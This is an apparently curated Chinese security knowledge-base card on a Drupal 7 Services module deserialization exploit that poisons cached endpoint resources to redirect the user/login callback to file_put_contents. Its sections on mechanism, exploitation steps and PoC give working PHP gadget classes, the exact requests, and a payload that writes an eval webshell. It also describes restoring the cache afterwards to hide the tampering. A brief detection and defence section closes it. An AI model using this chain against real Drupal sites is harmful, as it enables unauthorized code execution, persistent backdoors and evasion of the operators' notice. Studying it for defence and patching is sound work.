---
id: web-php-deserialization-drupal-services-cache-poison-endpoint-callback-file-put-contents-rce
title: Drupal 7 Services 模块反序列化 → DrupalCacheArray(ThemeRegistry) 缓存投毒 services:<endpoint>:resources：把 endpoint action 的 callback 改为 file_put_contents，POST filename/data 写 webshell 后恢复原缓存
type: scenario
domain: web
path: web/php/deserialization
technique: drupal-services-cache-poison-endpoint-callback-file-put-contents-rce
tags:
- php
- drupal
- deserialization
- object-injection
- cache-poisoning
- rce
- webshell
- file-put-contents
- services-module
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1523
  verified_at: '2026-12-22T10:22:07+08:00'
  notes: 已对照原文核对：ThemeRegistry extends DrupalCacheArray 缓存投毒 services:<endpoint>:resources、把 user/login 的 action callback 改为 file_put_contents 并定义 filename/data 参数（access callback is_string）、POST JSON 写 webshell 后再恢复缓存，机制与原文 EXP 一致；dedup_review 成立：与既有 DrupalCacheArray 写 cache_form 经 system/ajax 触发 RCE 的卡共用 gadget 但缓存目标与消费点不同；原文无 CVE 编号、无明确版本区间，未设 affected_versions；外部来源名已去除；图片外链未本地化
url: /docs/web/php/deserialization/web-php-deserialization-drupal-services-cache-poison-endpoint-callback-file-put-contents-rce/
draft: false
kb_aliases:
- Drupal Services RCE
- DrupalCacheArray 缓存投毒
- ThemeRegistry 反序列化
- services endpoint resources cache
- file_put_contents callback 写马
- SA-CONTRIB-2017-029
- Drupal 7 Services 反序列化 RCE
---

## 一句话结论

Drupal 7 Services 模块的 REST 解析器把 `application/vnd.php.serialized` 请求体直接 `unserialize()`；提交一个 `ThemeRegistry extends DrupalCacheArray` 的序列化对象（`cid = services:<endpoint>:resources`、`bin = cache`，storage 里把 `user` 控制器 `login` 动作的 `callback` 改成 `file_put_contents`、参数取自 POST 的 `filename`/`data`），对象析构时 `DrupalCacheArray::__destruct()` 把篡改后的资源定义写回 cache；随后向该 endpoint 的 `user/login` POST `{"filename":"xxx.php","data":"<?php ...?>"}` 即触发 `file_put_contents` 在站点任意路径写 webshell，最后再投毒一次恢复原缓存。

## 原理

- **入口**：`services/servers/rest_server/includes/ServicesParser.inc` 中 `ServicesParserPHP::parse()` → `unserialize($context->getRequestBody())`，`Content-Type: application/vnd.php.serialized` 默认启用。
- **Services 的 endpoint/resources 定义存在 cache 里**：每个 endpoint 的资源（controller/action/args/callback 等）由 Services 模块序列化存入缓存 `services:<endpoint>:resources`（bin `cache`）；模块处理请求时从缓存读资源定义并按其中的 `callback` 调用。
- **DrupalCacheArray 让攻击者能写缓存**：`DrupalCacheArray::__destruct()` 遍历 `$this->keysToPersist`，把 `$this->storage` 中的对应数据通过 `cache_set($this->cid, $data, $this->bin)` 写入缓存表；`cid`/`bin`/`storage` 全部由反序列化对象控制。EXP 用 `ThemeRegistry extends DrupalCacheArray`，构造时把传入的原始 resources 缓存数组的 `$storage['user']['actions']['login']` 改成：
  - `'callback' => 'file_put_contents'`
  - `'access callback' => 'is_string'`、`'access arguments' => ['a string']`（绕过 access 校验）
  - `'args'` 定义两个参数：`filename`、`data`，来源 `['data' => 'filename']`、`['data' => 'data']`（取自 POST 数据）
  - 并把该 action 标记 `enabled => 1`。
- **触发**：POST 到 `<endpoint>/user/login`（JSON：`{"filename": "...", "data": "..."}`），Services 从缓存读到被改写的 login 资源，按 `callback` 调 `file_put_contents($filename, $data)` → 写入任意文件（EXP 写 `dixuSOspsOUU.php`，内容 `<?php eval(file_get_contents('php://input')); ?>`）。
- **恢复**：再用 `ThemeRegistry`（controller/action 传 null）把原始 resources 数组写回缓存，避免破坏 endpoint。
- **原文的另一表述**：也可通过 SQL 注入修改 `services_endpoint` 表中 login 对应的 resource 字段，改完访问 /user/login 创建后门后恢复原数据；EXP 实际走的是 cache 投毒。

## 触发条件

- Services 模块 REST endpoint 启用 `application/vnd.php.serialized` 解析器（同 SQLi 卡的入口）。
- 已知 endpoint 名与资源（user/login）。
- 能通过 SQLi（同文另一手法）先取得 `services:<endpoint>:resources` 缓存原值（用于改写与恢复），或能自行构造完整 resources 数组。
- Web 进程对目标路径可写。

## 利用步骤

1. 用 SQLi（见关联卡）读出 `cache` 表 `cid='services:<endpoint>:resources'` 的原值（EXP 把 `($sql_cache)` 放进 `signature` 字段带出），并取得管理员会话/凭据。
2. 构造 `ThemeRegistry` 对象：`cid=services:<endpoint>:resources`、`bin=cache`、`storage=<原 resources 数组，其中 user.actions.login 改为 callback=file_put_contents 并定义 filename/data 参数>`、`keysToPersist` 覆盖这些 key。
3. `serialize([$tr])` 作为 body，POST `<endpoint>/user/login`，`Content-Type: application/vnd.php.serialized` → 反序列化触发 `__destruct` → 缓存被改写。
4. POST `<endpoint>/user/login`，`Content-Type: application/json`，body `{"filename":"dixuSOspsOUU.php","data":"<?php eval(file_get_contents('php://input')); ?>"}` → 触发 `file_put_contents` 写 webshell。
5. 再次用 ThemeRegistry（controller/action 传 null）把原始 resources 写回缓存，恢复 endpoint。
6. 访问 `http://<target>/dixuSOspsOUU.php`，POST PHP 代码执行。

## PoC

原文 EXP 的 Stage 2/3 核心（已去掉来源注释）：

```php
class DrupalCacheArray{
    protected $cid = "services:endpoint_name:resources";
    protected $bin = 'cache';
    protected $keysToPersist = [];
    protected $storage = [];
    function __construct($storage, $endpoint, $controller, $action) {
        $settings = ['services' => ['resource_api_version' => '1.0']];
        $this->cid = "services:$endpoint:resources";
        if(isset($controller)) {
            $storage[$controller]['actions'][$action] = [
                'help' => 'Writes data to a file',
                'callback' => 'file_put_contents',
                'access callback' => 'is_string',
                'access arguments' => ['a string'],
                'args' => [
                    0 => ['name' => 'filename', 'type' => 'string', 'description' => 'Path to the file',
                          'source' => ['data' => 'filename'], 'optional' => false],
                    1 => ['name' => 'data', 'type' => 'string', 'description' => 'The data to write',
                          'source' => ['data' => 'data'], 'optional' => false],
                ],
                'file' => ['type' => 'inc', 'module' => 'services', 'name' => 'resources/user_resource'],
                'endpoint' => $settings
            ];
            $storage[$controller]['endpoint']['actions'] += [$action => ['enabled' => 1, 'settings' => $settings]];
        }
        $this->storage = $storage;
        $this->keysToPersist = array_fill_keys(array_keys($storage), true);
    }
}
class ThemeRegistry extends DrupalCacheArray { protected $persistable; protected $completeRegistry; }

// 1) 投毒：POST serialize([new ThemeRegistry($cache, $endpoint, 'user', 'login')])  Content-Type: application/vnd.php.serialized
// 2) 写马：POST <endpoint>/user/login  Content-Type: application/json  {"filename":"dixuSOspsOUU.php","data":"<?php eval(file_get_contents('php://input')); ?>"}
// 3) 恢复：POST serialize([new ThemeRegistry($cache, $endpoint, null, null)])
```

## 变体与关联

- 同入口 SQLi（先取缓存原值/管理员凭据）：`web-php-deserialization-drupal-services-php-serialized-unserialize-sqli`。
- 同 gadget（`DrupalCacheArray::__destruct` → `cache_set`）的另一种消费：`web-php-deserialization-drupal-cachearray-destruct-cache-form-process-attached-pop-rce`（写 cache_form → system/ajax 的 drupal_process_form/#attached 回调 RCE）——本条把缓存投到 `services:<endpoint>:resources`，让 Services endpoint 的 action callback 变成 `file_put_contents`。
- 其它 Drupal 反序列化 RCE：`web-php-deserialization-drupal-cve-2017-6920-yaml-php-object-tag-guzzle-fnstream-rce`、`web-php-deserialization-drupal-cve-2019-6340-hal-json-guzzle-fnstream-rce`。

## 检测与防御

- 关闭 `application/vnd.php.serialized` 解析器（原文建议：默认开启，不使用时应关闭）；升级 Services 模块（原文附录指向 SA-CONTRIB-2017-029）。
- 反序列化类白名单；校验 `services:*:resources` 缓存与 endpoint 配置一致性。
- 检测：cache 表 `cid like 'services:%:resources'` 的数据中出现 `file_put_contents`/异常 callback；POST body 含 `DrupalCacheArray`/`ThemeRegistry` 序列化对象；`user/login` 后紧跟带 `filename`/`data` 字段的 JSON 请求。

## 局限

- 原文未给 CVE 编号（附录链接为 SA-CONTRIB-2017-029），测试环境 Drupal 7.54；未写明确受影响版本区间，未设 affected_versions。
- 原文图片为外链未本地化，未能核对；EXP 来自原文引用的公开研究代码（卡内仅摘录关键类）。
